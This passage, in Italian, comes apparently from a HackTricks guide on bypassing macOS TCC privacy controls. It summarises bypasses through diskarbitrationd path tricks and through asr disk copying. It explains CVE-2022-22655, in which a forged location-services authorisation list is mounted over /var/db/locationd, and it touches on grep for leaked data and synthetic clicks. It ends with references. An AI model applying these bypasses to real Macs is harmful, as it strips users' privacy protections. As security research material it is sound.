Come spiegato nell'[analisi tecnica originale](https://www.kandji.io/blog/macos-audit-story-part2), questa CVE sfruttava `diskarbitrationd`.<sup>[[16]](#references)</sup>

La funzione `DADiskMountWithArgumentsCommon` del framework pubblico `DiskArbitration` eseguiva i controlli di sicurezza. Tuttavia, era possibile aggirarli chiamando direttamente `diskarbitrationd` e usando così elementi `../` nei percorsi e collegamenti simbolici.

Ciò consentiva a un aggressore di eseguire montaggi arbitrari in qualsiasi posizione, anche sopra il database TCC, grazie all'autorizzazione `com.apple.private.security.storage-exempt.heritable` di `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>riconoscimento vocale automatico (ASR)

Lo strumento **`/usr/sbin/asr`** consentiva di copiare l'intero disco e montarlo in un'altra posizione, aggirando le protezioni di TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Servizi di localizzazione

I servizi di localizzazione **non** vengono archiviati in un database TCC come gli altri servizi. Sono gestiti da `locationd`, che mantiene una propria lista di autorizzazioni in **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Ogni voce è indicizzata per client (ID bundle o percorso dell'eseguibile) e contiene campi come `Authorized`, `BundleId`, `Executable` e `Registered`.<sup>[[4]](#references)</sup>

Il file `clients.plist` è protetto da Sandbox/TCC e non può essere modificato nemmeno con i privilegi di root, ma **la directory `/var/db/locationd/` non era protetta dal montaggio**. Pertanto, un utente malintenzionato con privilegi di root poteva creare un'immagine disco contenente un proprio file `clients.plist` (con il proprio binario contrassegnato come `Authorized`), montarla sulla directory e riavviare `locationd` per rendere effettiva la lista di autorizzazioni contraffatta.<sup>[[3]](#references)</sup>

> [!TIP]
> È lo stesso schema degli aggiramenti di TCC tramite `hdiutil`/`mount` descritti sopra: il *file* è protetto, ma *la directory in cui si trova* no, quindi si sostituisce l'intera directory anziché il file.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Tramite le app di avvio


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Tramite grep

In diversi casi, i file archiviano informazioni sensibili, come email, numeri di telefono, messaggi... in posizioni non protette (cosa che Apple considera una vulnerabilità).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Clic sintetici

Questo non funziona più, ma [**in passato funzionava**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Un altro metodo che usa gli [**eventi CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [CVE-2020–9934: aggirare il framework macOS Transparency, Consent, and Control (TCC)](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Elusione delle protezioni della privacy degli utenti di macOS TCC, per caso e per scelta progettuale](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Aggiramento dei servizi di localizzazione TCC (segnalazione originale)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Dov'è finita Carmen Sandiego: abuso dei servizi di localizzazione su macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: l'elusione di TCC ruba dati da iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (variabili d'ambiente SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Entitlement per consentire le variabili d'ambiente DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Notarizzazione: il runtime rafforzato](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Scoperto un aggiramento TCC zero-day nel malware XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "Ciò che accade sul tuo Mac, rimane su iCloud di Apple?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Una nuova vulnerabilità di macOS, "powerdir", potrebbe consentire l'accesso non autorizzato ai dati degli utenti](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Cambiare la directory home e aggirare TCC, ovvero CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Riprodurre musica e aggirare TCC, alias CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Come derubare una volpe (Firefox)](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Aggirare TCC con Telegram su macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Alla scoperta delle vulnerabilità Apple: audit di diskarbitrationd e storagekitd, parte 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: clic sintetici e tap degli eventi di CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Prova di concetto](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Impostare le variabili d'ambiente su OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: aggiramento di TCC ed escalation dei privilegi tramite mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: aggiramento di TCC montando sopra il database TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Oltre 20 modi per aggirare i meccanismi di privacy di macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Una vittoria schiacciante contro TCC - Oltre 20 NUOVI modi per aggirare i meccanismi di privacy di macOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Da Spotlight ad Apple Intelligence — Sfruttare una vulnerabilità 0-day per sottrarre i dati che alimentano l'IA di macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
